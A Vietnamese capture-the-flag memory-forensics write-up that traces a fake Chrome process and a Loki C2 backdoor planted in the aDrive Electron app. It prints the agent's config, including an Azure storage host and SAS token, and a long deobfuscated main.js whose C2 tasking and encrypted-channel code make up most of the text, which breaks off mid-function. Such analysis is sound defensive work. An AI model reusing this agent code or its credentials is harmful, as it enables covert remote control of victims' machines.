













Q1:7832_9020
 > Submit the PIDs of all malicious processes and hacked processes, sorted in ascending numerical order and concatenated with underscores ('_').

Đầu tiên mình lọc với pslist để thu thập các process.
<img width="1673" height="892" alt="image" src="https://github.com/user-attachments/assets/9ab2347d-12e4-4279-a432-3ff78f832238" />

Mình thu được 1 loạt các process khả nghi như sau:


```plaintext
PID   PPID  ImageFileName  CreateTime
7800  1072  Obsidian.exe   2025-07-05 12:38:32
6940  1072  哔哩哔哩.exe    2025-07-05 12:39:15
9020  804   chrome.exe     2025-07-05 12:49:07
7292  1072  aDrive.exe     2025-07-05 13:05:00
6180  7292  aDrive.exe     2025-07-05 13:05:06
1272  7292  aDrive.exe     2025-07-05 13:05:06
7832  7292  aDrive.exe     2025-07-05 13:05:06
```


### chrome.exe (PID 9020)

Process này có nhiều điểm bất thường:

- PPID là 804, nhưng không có process nào mang PID 804 trong dump → process cha đã bị kill sau khi spawn nó.
- Chrome thật khi chạy luôn sinh ra hàng loạt process con (renderer, gpu-process, utility...). Còn PID 9020 chạy đơn độc, không có process con nào, chỉ có 4 thread.

Kết hợp với phần trước (người dùng bị lừa tải bản "update Chrome" giả), có thể kết luận chrome.exe 9020 là process độc hại.

### aDrive.exe (PID 7832)

Ba app Electron (Obsidian, bilibili, aDrive) đều có thể là mục tiêu bị cấy backdoor, nên mình kiểm tra command line của chúng:



Mình dùng bash để kiểm tra đường dẫn cũng như tham số của các process khả nghi đó: ```vol -f dump.raw windows.cmdline --pid 9020 6940 5844 1168 7760 3756 4832 7336 7800 1444 1116 5704 7292 6180 1272 7832```

<img width="1703" height="908" alt="image" src="https://github.com/user-attachments/assets/8b261e5e-fc99-4ead-8fae-c17e8a0cfab0" />

Mình tìm thấy hát hiện quan trọng nhất nằm ở dòng của aDrive 7832:
```--app-path="C:\Users\Administrator\AppData\Local\Programs\aDrive\resources\app"```

so với bilibili: ```--app-path="C:\Program Files\bilibili\resources\app.asar"```

App Electron bình thường sẽ đóng gói code trong file app.asar. Ở aDrive, app lại chạy từ thư mục resources\app\. Đây đúng là dấu hiệu của Loki: nó xoá/đổi tên app.asar rồi thả code JS của nó vào resources\app\, để mỗi lần người dùng mở aDrive là backdoor chạy theo. Thêm vào đó, aDrive được mở lúc 13:05, sau giai đoạn tấn công.

Mình tìm hiểu về Loki C2 qua nguồn này: ```https://github.com/Sec-Fork/Loki-2```

Quay trở lại với task 1, đề hỏi mình nộp PID của 2 nhóm process:

Malicious process: process do attacker tạo ra, bản chất là mã độc.
Hacked process: process của một phần mềm hợp pháp, nhưng đã bị attacker can thiệp để chạy code độc bên trong.

Qua đó mình chốt lại được 9020 là mã độc giả danh Chrome, 7832 là aDrive bị Loki chiếm. Sắp tăng dần ta được 7832_9020

Q2: cloud0984acv0udka54s78a.blob.core.windows.net
> What is the host used by the encrypted channel?


Loki C2 không dùng server C2 truyền thống mà sử dụng Azure Blob Storage làm kênh liên lạc: attacker ghi task vào blob, agent đọc task, thực thi rồi ghi kết quả ngược lại vào blob. Vì vậy host cần tìm chính là storage account Azure mà agent kết nối tới.

Dump memory của process bị hack (PID 7832) và tìm các chuỗi liên quan tới Azure Blob:
```plaintext
vol -f dump.raw -o out windows.memmap --pid 7832 --dump
strings -a out/pid.7832.dmp | grep -E "blob\.core\.windows\.net" | sort -u
```

<img width="1644" height="607" alt="image" src="https://github.com/user-attachments/assets/f9566981-30e8-4e17-884c-bdb3ca7bcb5d" />

Q3: 
> What are the encryption algorithm, encryption mode, key, and iv used in the encrypted channel?

Loki được viết bằng JavaScript và chạy trong môi trường Node.js của Electron, nên việc mã hoá dữ liệu gửi lên Azure Blob sử dụng module `crypto` với hàm `createCipheriv()`. Key và IV được hardcode trong config của agent.

Đầu tiên, tìm các file mà Loki đã thả vào thư mục `resources\app` của aDrive:

```plaintext
vol -f dump.raw windows.filescan | grep -i "aDrive\\\\resources\\\\app"
```

Dump các file JS ra để đọc:

```plaintext
vol -f dump.raw -o loki windows.dumpfiles --virtaddr <offset>
```

Dump ra và dọc nội dung của file config mình thu được đoạn mã js đã bị obfucations.

<img width="1697" height="852" alt="image" src="https://github.com/user-attachments/assets/45ab0115-52d7-45f1-9be8-36a93b1f4294" />

Code của Loki được làm rối bằng obfuscator.io (javascript-obfuscator), kiểu phổ biến nhất trong malware JS.
Để obfucations mình dùng ```https://webcrack.netlify.app/```
Mình thu được đoạn mã nguồn như sau:

```
module.exports = {
  storageAccount: "cloud0984acv0udka54s78a.blob.core.windows.net",
  metaContainer: "mzl80liqhujwg",
  sasToken: "sv=2024-11-04&ss=bfqt&srt=sco&sp=rwdlacupiytfx&se=2025-09-01T13:01:05Z&st=2025-07-05T05:01:05Z&spr=https,http&sig=tlLQEkjRjUX4zJpYw%2FK7VDkbX%2BTlOCVNhWlkHa5h8fc%3D",
  p2pPort: 3000,
  mode: "egress"
};
```
Không thấy cặp key và iv nên mình nghĩ nó nằm trong file main.js, mình sẽ thử trích ra và obfucations.
Main.js:
```
const {
  app,
  BrowserWindow,
  ipcMain
} = require("electron");
const crypto = require("crypto");
const {
  log
} = require("console");
const os = require("os");
const fsp = require("fs").promises;
const {
  spawn
} = require("child_process");
const path = require("path");
const dns = require("dns");
const net = require("net");
let customDnsServer = null;
const config = require("./config.js");
global.mode = !config.mode || config.mode !== "egress" && !config.mode.startsWith("link-") ? "egress" : config.mode;
global.TCPServer = null;
global.TCPLinkAgent = null;
global.init = false;
global.debug = true;
global.mainWindow = null;
global.agent = null;
global.scexecNodePath = "./scexec.node";
global.assemblyNodePath = "./assembly.node";
global.path_coffloader = "./COFFLoader.node";
global.STORAGE_ACCOUNT = config.storageAccount;
global.META_CONTAINER = config.metaContainer;
global.SAS_TOKEN = config.sasToken;
global.P2P_CHALLENGE = config.metaContainer;
global.P2P_PORT = config.p2pPort || null;
class Container {
  constructor() {
    this.name = generateUUID(10);
    this.key = generateAESKey();
    this.blobs = {
      checkin: "c-" + generateUUID(12),
      in: "i-" + generateUUID(12)
    };
  }
  setName(_0x10b217) {
    this.name = _0x10b217;
  }
  setKey(_0x2b95ec) {
    this.key = {
      key: _0x2b95ec.key,
      iv: _0x2b95ec.iv
    };
  }
}
class Agent {
  constructor() {
    this.agentid = generateUUID(16);
    this.container = new Container();
    this.checkin = Date.now();
    this.sleepinterval = 5;
    this.sleepjitter = 15;
    this.thissleep = 5000;
    this.storageAccount = "";
    this.metaContainer = "";
    this.sasToken = "";
    this.cwd = "";
  }
  setAgentId(_0x65f7e2) {
    this.agentid = _0x65f7e2;
  }
  setContainer(_0x23e2d0) {
    this.container = _0x23e2d0;
  }
  setStorageConfig(_0x5c8b8c, _0x481304, _0x84e940) {
    this.storageAccount = _0x5c8b8c;
    this.metaContainer = _0x481304;
    this.sasToken = _0x84e940;
  }
  setCwd(_0x2d8a2f) {
    this.cwd = _0x2d8a2f;
  }
  setWindow(_0x1c451a) {
    this.window = _0x1c451a;
  }
}
class Task {
  constructor(_0x1b0362, _0x1cb85e, _0xf5c4 = null, _0x15af4f = null) {
    this.outputChannel = _0x1b0362;
    this.command = _0x1cb85e;
    this.uploadChannel = _0xf5c4;
    this.taskid = _0x15af4f;
  }
}
function debug(_0x41ee23) {
  if (global.debug) {
    const _0xad2fce = new Date().toISOString();
    log("[" + _0xad2fce + "] " + _0x41ee23);
  }
}
async function createWindow() {
  let _0x36988b = new BrowserWindow({
    width: 0,
    height: 0,
    show: false,
    skipTaskbar: true,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false,
      backgroundThrottling: false,
      v8CacheOptions: "none"
    }
  });
  _0x36988b.loadFile("renderer.html");
  debug("Window created");
  return _0x36988b;
}
app.on("window-all-closed", () => {});
app.on("ready", async () => {
  try {
    debug("App is ready, creating main window...");
    global.mainWindow = await createWindow();
    if (!global.mainWindow) {
      throw new Error("Failed to create main window");
    }
    global.agent = new Agent();
    global.agent.setStorageConfig(global.STORAGE_ACCOUNT, global.META_CONTAINER, global.SAS_TOKEN);
    global.agent.setCwd(process.cwd());
    debug("[READY] Storage config:");
    debug("[READY] |_ storageAccount: " + global.agent.storageAccount);
    debug("[READY] |_ metaContainer: " + global.agent.metaContainer);
    debug("[READY] |_ sasToken: " + global.agent.sasToken);
    debug("[READY] Agent object properties:");
    debug("[READY] |_ agentid: " + global.agent.agentid);
    debug("[READY] |_ checkin: " + global.agent.checkin);
    debug("[READY] |_ sleepinterval: " + global.agent.sleepinterval);
    debug("[READY] |_ sleepjitter: " + global.agent.sleepjitter);
    debug("[READY] |_ thissleep: " + global.agent.thissleep);
    debug("[READY] |_ cwd: " + global.agent.cwd);
    debug("[READY] Container object:");
    debug("\t" + JSON.stringify(global.agent.container));
    let _0x3e1020 = 0;
    if (global.mode == "link-tcp") {
      debug("Starting TCP server on port " + global.P2P_PORT + "...");
      global.TCPServer = new TCPServer(global.P2P_PORT, global.P2P_CHALLENGE, global.agent.agentid);
      try {
        await global.TCPServer.start();
        debug("TCP server started successfully on port " + global.P2P_PORT);
        debug("Waiting for client to connect and authenticate...");
        await global.TCPServer.waitForClient();
        debug("Client connected and authenticated successfully");
      } catch (_0x3f41b3) {
        debug("Failed to start TCP server or wait for client: " + _0x3f41b3.message + "\r\n" + _0x3f41b3.stack);
        return;
      }
    }
    while (true) {
      let _0x140fd1 = await init();
      if (_0x140fd1 === true) {
        debug("Initialization successful");
        break;
      } else {
        _0x3e1020++;
        debug("Initialization failed for " + _0x3e1020 + " time, retrying in 20 seconds... ");
        await new Promise(_0x58a49f => setTimeout(_0x58a49f, 20000));
      }
    }
    await TaskLoop();
  } catch (_0x9c0100) {
    debug("Error during initialization: " + _0x9c0100.message);
    debug("Error stack: " + _0x9c0100.stack);
    app.quit();
  }
});
class TCPAgent {
  constructor(_0x367998 = {}) {
    this.config = {
      hostname: _0x367998.hostname,
      port: _0x367998.port,
      password: _0x367998.password,
      maxReconnectDelay: 30000,
      initialReconnectDelay: 1000,
      requestTimeout: 30000
    };
    this.client = null;
    this.isConnected = false;
    this.reconnectAttempts = 0;
    this.buffer = "";
    this.p2p_aes = null;
    this.onMessageCallback = null;
    this.onConnectCallback = null;
    this.onDisconnectCallback = null;
    this.onErrorCallback = null;
  }
  async generateKeyAndIV(_0x317da7) {
    const _0x5724ec = "fixed-salt";
    const _0x14a43f = crypto.pbkdf2Sync(_0x317da7, _0x5724ec, 100000, 32, "sha256");
    const _0x3f0f05 = crypto.pbkdf2Sync(_0x317da7, _0x5724ec + "iv", 100000, 16, "sha256").slice(0, 16);
    return {
      key: _0x14a43f,
      iv: _0x3f0f05
    };
  }
  async encrypt(_0x2126af, _0x5b1adf, _0x135d14) {
    const _0x119ff4 = crypto.createCipheriv("aes-256-cbc", _0x5b1adf, _0x135d14);
    let _0x465e15 = "";
    if (Buffer.isBuffer(_0x2126af)) {
      _0x465e15 = Buffer.concat([_0x119ff4.update(_0x2126af), _0x119ff4.final()]);
    } else {
      _0x465e15 = _0x119ff4.update(_0x2126af, "utf8", "hex");
      _0x465e15 += _0x119ff4.final("hex");
    }
    return _0x465e15;
  }
  async decrypt(_0x5271db, _0xde976e, _0x8ba945) {
    try {
      const _0x5f435f = crypto.createDecipheriv("aes-256-cbc", _0xde976e, _0x8ba945);
      let _0x4572b2 = "";
      if (Buffer.isBuffer(_0x5271db)) {
        _0x4572b2 = Buffer.concat([_0x5f435f.update(_0x5271db), _0x5f435f.final()]);
      } else {
        _0x4572b2 = _0x5f435f.update(_0x5271db, "hex", "utf8");
        _0x4572b2 += _0x5f435f.final("utf8");
      }
      return _0x4572b2;
    } catch (_0x4eae5c) {
      debug("Error in decrypt(): " + _0x4eae5c + " " + _0x4eae5c.stack);
      return null;
    }
  }
  async base64Encode(_0x177cbc) {
    try {
      if (typeof _0x177cbc === "string") {
        _0x177cbc = Buffer.from(_0x177cbc, "utf-8");
      } else if (!Buffer.isBuffer(_0x177cbc)) {
        _0x177cbc = Buffer.from(JSON.stringify(_0x177cbc), "utf-8");
      }
      return _0x177cbc.toString("base64");
    } catch (_0x5d2987) {
      return null;
    }
  }
  async base64Decode(_0x232bdc) {
    try {
      const _0x48e129 = Buffer.from(_0x232bdc, "base64");
      return _0x48e129.toString("utf-8");
    } catch (_0x27a66b) {
      return null;
    }
  }
  async connect() {
    if (!this.config.hostname || !this.config.port || !this.config.password) {
      throw new Error("Missing required parameters: hostname, port, and password are required");
    }
    this.client = new net.Socket();
    this.client.connect(this.config.port, this.config.hostname, async () => {
      debug("Connected to server");
      this.isConnected = true;
      this.reconnectAttempts = 0;
      this.p2p_aes = await this.generateKeyAndIV(this.config.password);
      const _0x2228a7 = await this.encrypt(this.config.password, this.p2p_aes.key, this.p2p_aes.iv);
      const _0x125a7b = await this.base64Encode(_0x2228a7);
      this.client.write(_0x125a7b + "\n");
      if (this.onConnectCallback) {
        this.onConnectCallback();
      }
    });
    this.setupEventHandlers();
  }
  setupEventHandlers() {
    this.client.on("data", async _0x37dde7 => {
      const _0x27c51d = await this.base64Decode(_0x37dde7.toString());
      const _0xb22cc1 = await this.decrypt(_0x27c51d, this.p2p_aes.key, this.p2p_aes.iv);
      this.buffer += _0xb22cc1;
      const _0x4f0e2b = this.buffer.split("\n");
      this.buffer = _0x4f0e2b.pop();
      for (const _0x4e4fae of _0x4f0e2b) {
        if (!_0x4e4fae.trim()) {
          continue;
        }
        if (_0x4e4fae.trim() === "AUTH_SUCCESS") {
          debug("Authentication successful");
          continue;
        } else if (_0x4e4fae.trim() === "AUTH_FAILED") {
          debug("Authentication failed");
          this.disconnect();
          return;
        }
        try {
          const _0x1d7d77 = JSON.parse(_0x4e4fae);
          if (_0x1d7d77.headers && _0x1d7d77.headers["x-ms-meta-link"]) {
            const _0x529d58 = _0x1d7d77.headers["x-ms-meta-link"];
            _0x1d7d77.headers["x-ms-meta-link"] = _0x529d58 ? _0x529d58 + "," + global.agent.agentid : global.agent.agentid;
          }
          debug("Received web request from server:");
          debug("Task ID: " + _0x1d7d77.taskId);
          debug("Agent ID: " + _0x1d7d77.agentId);
          debug("URL: " + _0x1d7d77.url);
          debug("Method: " + _0x1d7d77.method);
          debug("Headers: " + JSON.stringify(_0x1d7d77.headers));
          debug("Body: " + _0x1d7d77.body);
          if (!_0x1d7d77.url) {
            throw new Error("Missing required field: url");
          }
          const _0x5d5dbc = _0x1d7d77.method || "GET";
          const _0x1211d5 = _0x1d7d77.headers || {};
          const _0x5e08bd = {
            "Cache-Control": "no-cache, no-store, must-revalidate",
            Pragma: "no-cache",
            Expires: "0"
          };
          const _0x25bd39 = new URL(_0x1d7d77.url);
          const _0x5748c4 = _0x25bd39.hostname;
          const _0x4255ce = _0x25bd39.pathname + _0x25bd39.search;
          let _0xaff6ce = {
            hostname: _0x5748c4,
            path: _0x4255ce,
            port: 80,
            method: _0x5d5dbc,
            headers: {
              ..._0x5e08bd,
              ..._0x1211d5
            },
            signal: AbortSignal.timeout(this.config.requestTimeout)
          };
          if (_0x1d7d77.body !== undefined && !["GET", "HEAD"].includes(_0x5d5dbc.toUpperCase())) {
            if (_0x5d5dbc === "PUT" && _0x1211d5["Content-Type"] === "text/plain") {
              _0xaff6ce.body = _0x1d7d77.body;
            } else {
              _0xaff6ce.body = _0x1d7d77.body;
            }
          }
          debug("Sending request with options:", JSON.stringify(_0xaff6ce, null, 2));
          try {
            const _0x28b0fa = await func_Web_Request(_0xaff6ce, _0xaff6ce.body, _0x1d7d77.isBytes);
            debug("Response status: " + _0x28b0fa.status + " " + _0x28b0fa.statusText);
            let _0x397c3c = "";
            if (_0x1d7d77.isBytes) {
              const _0x4d0752 = await _0x28b0fa.data.arrayBuffer();
              _0x397c3c = Buffer.from(_0x4d0752);
            } else {
              _0x397c3c = await _0x28b0fa.data;
            }
            const _0x26abeb = {
              status: _0x28b0fa.status,
              statusText: _0x28b0fa.statusText,
              headers: _0x28b0fa.headers,
              data: _0x397c3c,
              agentId: _0x1d7d77.agentId,
              taskId: _0x1d7d77.taskId
            };
            debug("Response object: " + JSON.stringify(_0x26abeb));
            const _0x3fcb58 = await this.encrypt(JSON.stringify(_0x26abeb) + "\n", this.p2p_aes.key, this.p2p_aes.iv);
            const _0x1aa592 = await this.base64Encode(_0x3fcb58);
            this.client.write(_0x1aa592);
            debug("Sent response back to server");
          } catch (_0x29ab54) {
            debug("Fetch error:", _0x29ab54);
            if (_0x29ab54.name === "AbortError") {
              throw new Error("Request timed out after " + this.config.requestTimeout + " seconds");
            }
            throw _0x29ab54;
          }
        } catch (_0x3db633) {
          debug("Error processing request:", _0x3db633);
          const _0x5bb6a8 = {
            error: _0x3db633.message,
            agentId: currentRequest?.agentId,
            taskId: currentRequest?.taskId
          };
          try {
            const _0x53d4ed = await this.encrypt(JSON.stringify(_0x5bb6a8) + "\n", this.p2p_aes.key, this.p2p_aes.iv);
            const _0x2b04d8 = await this.base64Encode(_0x53d4ed);
            this.client.write(_0x2b04d8);
            debug("Sent error response to server");
          } catch (_0x7b4b01) {
            debug("Failed to encrypt error response:", _0x7b4b01);
          }
        }
      }
    });
    this.client.on("end", () => {
      debug("Connection ended");
      this.isConnected = false;
      if (this.onDisconnectCallback) {
        this.onDisconnectCallback();
      }
    });
    this.client.on("error", _0xc50f85 => {
      debug("Connection error:", _0xc50f85);
      this.isConnected = false;
      if (this.onErrorCallback) {
        this.onErrorCallback(_0xc50f85);
      }
    });
  }
  async sendMessage(_0x4e37bc) {
    if (!this.isConnected) {
      throw new Error("Not connected to server");
    }
    try {
      const _0x42d150 = await this.encrypt(JSON.stringify(_0x4e37bc) + "\n", this.p2p_aes.key, this.p2p_aes.iv);
      const _0x5f0804 = await this.base64Encode(_0x42d150);
      this.client.write(_0x5f0804);
      return true;
    } catch (_0x24ef2c) {
      debug("Error sending message:", _0x24ef2c);
      return false;
    }
  }
  disconnect() {
    if (this.client) {
      this.client.destroy();
      this.isConnected = false;
    }
  }
  attemptReconnect() {
    if (this.isConnected) {
      return;
    }
    const _0x15edfc = Math.min(this.config.initialReconnectDelay * Math.pow(2, this.reconnectAttempts), this.config.maxReconnectDelay);
    debug("Attempting to reconnect in " + _0x15edfc + "ms...");
    setTimeout(() => {
      this.reconnectAttempts++;
      this.connect();
    }, _0x15edfc);
  }
}
class TCPServer {
  constructor(_0x57eb71, _0xe42f5e, _0x585f10) {
    this.server = null;
    this.authenticatedClients = new Set();
    this.requestQueue = [];
    this.isProcessingQueue = false;
    this.clientConnectedPromise = null;
    this.clientConnectedResolve = null;
    this.pendingResponses = new Map();
    this.port = _0x57eb71;
    this.password = _0xe42f5e;
    this.agentId = _0x585f10;
  }
  async start() {
    return new Promise((_0x39f7cd, _0x5d2df7) => {
      this.server = net.createServer(_0x3dcd05 => {
        let _0x571430 = false;
        let _0xd3fd13 = "";
        _0x3dcd05.on("data", async _0x1b8b89 => {
          _0xd3fd13 = "";
          const _0x3975e1 = _0x1b8b89.toString();
          global.p2p_aes = await generateKeyAndIV(this.password);
          try {
            const _0x91e110 = await func_Base64_Decode(_0x3975e1);
            if (!_0x91e110) {
              debug("[TCP-SERVER] Failed to decode base64 message");
              _0x3dcd05.end();
              return;
            }
            _0xd3fd13 = await func_Decrypt(_0x91e110, global.p2p_aes.key, global.p2p_aes.iv);
            _0xd3fd13 = _0xd3fd13;
            if (!_0xd3fd13) {
              debug("[TCP-SERVER] Failed to decrypt message");
              _0x3dcd05.end();
              return;
            }
          } catch (_0x22ad2f) {
            debug("[TCP-SERVER] Error processing message: " + _0x22ad2f.message);
            _0x3dcd05.end();
            return;
          }
          debug("[TCP-SERVER] Received message: " + _0xd3fd13);
          if (!_0x571430) {
            if (_0xd3fd13 === this.password) {
              debug("[TCP-SERVER] Authentication successful");
              _0x571430 = true;
              this.authenticatedClients.add(_0x3dcd05);
              let _0x5b27ab = await func_Encrypt("AUTH_SUCCESS\n", global.p2p_aes.key, global.p2p_aes.iv);
              let _0x341bc0 = await func_Base64_Encode(_0x5b27ab);
              _0x3dcd05.write(_0x341bc0);
              if (this.clientConnectedResolve) {
                this.clientConnectedResolve();
                this.clientConnectedResolve = null;
                this.clientConnectedPromise = null;
              }
            } else {
              debug("[TCP-SERVER] Authentication failed - invalid password");
              let _0x32edbe = await func_Encrypt("AUTH_FAILED\n", global.p2p_aes.key, global.p2p_aes.iv);
              let _0x451c7f = await func_Base64_Encode(_0x32edbe);
              _0x3dcd05.write(_0x451c7f);
              _0x3dcd05.end();
            }
            return;
          }
          try {
            const _0x4e2773 = JSON.parse(_0xd3fd13);
            debug("[TCP-SERVER] Response with taskId: " + _0x4e2773.taskId);
            debug("[TCP-SERVER] Response with agentid: " + _0x4e2773.agentId);
            const _0x422525 = this.pendingResponses.get(_0x4e2773.taskId);
            if (_0x422525) {
              _0x422525.resolve(_0x4e2773);
              this.pendingResponses.delete(_0x4e2773.taskId);
            }
            if (this.requestQueue.length > 0) {
              this.requestQueue.shift();
            }
            this.processNextRequest();
          } catch (_0x1d1378) {
            debug("[TCP-SERVER] Error parsing response: " + _0x1d1378.message);
            if (this.requestQueue.length > 0) {
              const _0xa141fb = this.requestQueue[0];
              _0xa141fb.reject(_0x1d1378);
              this.requestQueue.shift();
            }
          }
        });
        _0x3dcd05.on("end", () => {
          debug("[TCP-SERVER] Client disconnected (end event)");
          if (_0x571430) {
            for (const [_0x10ae3f, _0x308978] of this.pendingResponses) {
              _0x308978.reject(new Error("Client disconnected"));
              this.pendingResponses.delete(_0x10ae3f);
            }
            this.authenticatedClients.delete(_0x3dcd05);
            debug("[TCP-SERVER] Removed client from authenticated clients. Remaining clients: " + this.authenticatedClients.size);
            if (this.authenticatedClients.size === 0) {
              this.clientConnectedPromise = null;
              this.clientConnectedResolve = null;
            }
          }
        });
        _0x3dcd05.on("error", _0x3bf734 => {
          debug("[TCP-SERVER] Client connection error: " + _0x3bf734.message);
          if (_0x571430) {
            for (const [_0x1b2acc, _0x4d6a29] of this.pendingResponses) {
              _0x4d6a29.reject(new Error("Client connection error"));
              this.pendingResponses.delete(_0x1b2acc);
            }
            this.authenticatedClients.delete(_0x3dcd05);
            debug("[TCP-SERVER] Removed client from authenticated clients due to error. Remaining clients: " + this.authenticatedClients.size);
          }
        });
        _0x3dcd05.setTimeout(30000);
        _0x3dcd05.on("timeout", () => {
          debug("[TCP-SERVER] Client connection timed out");
          if (_0x571430) {
            for (const [_0x373aa6, _0x5ef755] of this.pendingResponses) {
              _0x5ef755.reject(new Error("Client connection timeout"));
              this.pendingResponses.delete(_0x373aa6);
            }
            this.authenticatedClients.delete(_0x3dcd05);
            debug("[TCP-SERVER] Removed client from authenticated clients due to timeout. Remaining clients: " + this.authenticatedClients.size);
          }
          TaskLoop();
        });
      });
      this.server.listen(this.port, () => {
        _0x39f7cd();
      });
      this.server.on("error", _0x427c49 => {
        _0x5d2df7(_0x427c49);
      });
    });
  }
  waitForClient() {
    if (this.authenticatedClients.size > 0) {
      return Promise.resolve();
    }
    this.clientConnectedPromise = null;
    this.clientConnectedResolve = null;
    this.clientConnectedPromise = new Promise(_0x236e15 => {
      this.clientConnectedResolve = _0x236e15;
    });
    return this.clientConnectedPromise;
  }
  stop() {
    return new Promise(_0x11a01e => {
      if (this.server) {
        this.server.close(() => {
          _0x11a01e();
        });
      } else {
        _0x11a01e();
      }
    });
  }
  generateTaskId() {
    return crypto.randomBytes(4).toString("hex");
  }
  async processNextRequest() {
    if (this.requestQueue.length === 0) {
      this.isProcessingQueue = false;
      return;
    }
    const _0x3fe22c = this.requestQueue[0];
    const _0xea4b02 = this.getNextAuthenticatedClient();
    if (!_0xea4b02) {
      while (this.requestQueue.length > 0) {
        const _0x5b4733 = this.requestQueue.shift();
        _0x5b4733.reject(new Error("No authenticated clients available"));
      }
      this.isProcessingQueue = false;
      return;
    }
    const _0x1aa708 = this.generateTaskId();
    const _0x40784f = {
      ..._0x3fe22c,
      taskId: _0x1aa708,
      agentId: this.agentId
    };
    this.pendingResponses.set(_0x1aa708, {
      resolve: _0x3fe22c.resolve,
      reject: _0x3fe22c.reject
    });
    let _0x32f432 = JSON.stringify(_0x40784f) + "\n";
    let _0xe90f07 = await func_Encrypt(_0x32f432, global.p2p_aes.key, global.p2p_aes.iv);
    let _0x15bd47 = await func_Base64_Encode(_0xe90f07);
    _0xea4b02.write(_0x15bd47);
  }
  getNextAuthenticatedClient() {
    if (this.authenticatedClients.size > 0) {
      return Array.from(this.authenticatedClients)[0];
    } else {
      return null;
    }
  }
  async makeWebRequest(_0xb929e7) {
    return new Promise((_0x1ef881, _0xf012ec) => {
      if (this.authenticatedClients.size === 0) {
        debug("[TCP-SERVER] No authenticated clients available");
        _0x1ef881(false);
        return;
      }
      const _0x5b9bc8 = {
        ..._0xb929e7,
        resolve: _0x1ef881,
        reject: _0xf012ec
      };
      this.requestQueue.push(_0x5b9bc8);
      if (!this.isProcessingQueue) {
        this.isProcessingQueue = true;
        this.processNextRequest();
      }
    });
  }
}
function generateAESKey() {
  const _0x1c3038 = {
    key: crypto.randomBytes(32),
    iv: crypto.randomBytes(16)
  };
  return _0x1c3038;
}
async function generateKeyAndIV(_0x48b1cb) {
  const _0x3690e6 = "fixed-salt";
  const _0x5cf614 = crypto.pbkdf2Sync(_0x48b1cb, _0x3690e6, 100000, 32, "sha256");
  const _0xd99e96 = crypto.pbkdf2Sync(_0x48b1cb, _0x3690e6 + "iv", 100000, 16, "sha256").slice(0, 16);
  return {
    key: _0x5cf614,
    iv: _0xd99e96
  };
}
function generateUUID(_0x43db7b) {
  if (_0x43db7b > 20) {
    _0x43db7b = 20;
  }
  if (_0x43db7b < 1) {
    return "";
  }
  const _0x24b49c = "abcdefghijklmnopqrstuvwxyz";
  const _0x7d4303 = _0x24b49c[Math.floor(Math.random() * _0x24b49c.length)];
  if (_0x43db7b === 1) {
    return _0x7d4303;
  }
  const _0x5ac577 = crypto.randomBytes(Math.ceil((_0x43db7b - 1) / 2)).toString("hex");
  return (_0x7d4303 + _0x5ac577).substring(0, _0x43db7b);
}
async function func_Encrypt(_0x30b16d, _0x269e6c, _0x3b74ff) {
  const _0x2cee7c = crypto.createCipheriv("aes-256-cbc", _0x269e6c, _0x3b74ff);
  let _0x55e6f6 = "";
  if (Buffer.isBuffer(_0x30b16d)) {
    _0x55e6f6 = Buffer.concat([_0x2cee7c.update(_0x30b16d), _0x2cee7c.final()]);
  } else {
    _0x55e6f6 = _0x2cee7c.update(_0x30b16d, "utf8", "hex");
    _0x55e6f6 += _0x2cee7c.final("hex");
  }
  return _0x55e6f6;
}
async function func_Decrypt(_0x59aa16, _0x50f4a3, _0xb01156) {
  try {
    const _0x53fe91 = crypto.createDecipheriv("aes-256-cbc", _0x50f4a3, _0xb01156);
    let _0xec3029 = "";
    if (Buffer.isBuffer(_0x59aa16)) {
      _0xec3029 = Buffer.concat([_0x53fe91.update(_0x59aa16), _0x53fe91.final()]);
    } else {
      _0xec3029 = _0x53fe91.update(_0x59aa16, "hex", "utf8");
      _0xec3029 += _0x53fe91.final("utf8");
    }
    return _0xec3029;
  } catch (_0x3ce673) {
    debug("Error in func_Decrypt() : " + _0x3ce673 + " " + _0x3ce673.stack);
    return null;
  }
}
async function func_Base64_Encode(_0x5baf71) {
  try {
    if (typeof _0x5baf71 === "string") {
      _0x5baf71 = Buffer.from(_0x5baf71, "utf-8");
    } else if (!Buffer.isBuffer(_0x5baf71)) {
      _0x5baf71 = Buffer.from(JSON.stringify(_0x5baf71), "utf-8");
    }
    return _0x5baf71.toString("base64");
  } catch (_0x3930f6) {
    return null;
  }
}
async function func_Base64_Decode(_0x3b9305) {
  try {
    const _0x31e0a9 = Buffer.from(_0x3b9305, "base64");
    return _0x31e0a9.toString("utf-8");
  } catch (_0x4fa621) {
    return null;
  }
}
async function func_Web_Request(_0x1def6d, _0x14ed71 = null, _0x3a6b01 = false) {
  if (!global.mainWindow || global.mainWindow.isDestroyed()) {
    debug("Main window is not available");
    global.mainWindow = await createWindow();
  }
  if (global.mainWindow.webContents.isLoading()) {
    await new Promise(_0x5ee461 => {
      global.mainWindow.webContents.once("did-finish-load", _0x5ee461);
    });
  }
  const _0x4c4b6b = "http://" + _0x1def6d.hostname + _0x1def6d.path;
  const _0x2e6598 = Date.now().toString();
  if (_0x14ed71) {
    if (!_0x1def6d.headers) {
      _0x1def6d.headers = {};
    }
    _0x1def6d.headers["Content-Length"] = Buffer.byteLength(_0x14ed71);
  }
  const _0x25ec8a = {
    url: _0x4c4b6b,
    method: _0x1def6d.method,
    headers: _0x1def6d.headers,
    body: _0x14ed71,
    isBytes: _0x3a6b01
  };
  if (global.mode == "link-tcp") {
    _0x25ec8a.requestId = _0x2e6598;
    _0x25ec8a.isBytes = _0x3a6b01;
    const _0x4816fc = await global.TCPServer.makeWebRequest(_0x25ec8a);
    debug("[WEB-REQUEST] Response : " + JSON.stringify(_0x4816fc));
    return _0x4816fc;
  }
  return new Promise((_0x51fc63, _0x26813c) => {
    const _0x377660 = (_0x2dc2a6, _0x4bcdec) => {
      debug("[WEB-REQUEST] Response status: " + _0x4bcdec.status);
      if (_0x4bcdec.error) {
        _0x26813c(new Error(_0x4bcdec.error));
        return;
      }
      _0x51fc63({
        response: _0x4bcdec,
        status: _0x4bcdec.status,
        data: _0x4bcdec.data
      });
    };
    ipcMain.once("web-request-response-" + _0x2e6598, _0x377660);
    if (_0x14ed71) {
      if (!_0x1def6d.headers) {
        _0x1def6d.headers = {};
      }
      _0x1def6d.headers["Content-Length"] = Buffer.byteLength(_0x14ed71);
    }
    try {
      global.mainWindow.webContents.send("make-web-request", {
        url: _0x4c4b6b,
        method: _0x1def6d.method,
        headers: _0x1def6d.headers,
        body: _0x14ed71,
        requestId: _0x2e6598,
        isBytes: _0x3a6b01
      });
    } catch (_0x102444) {
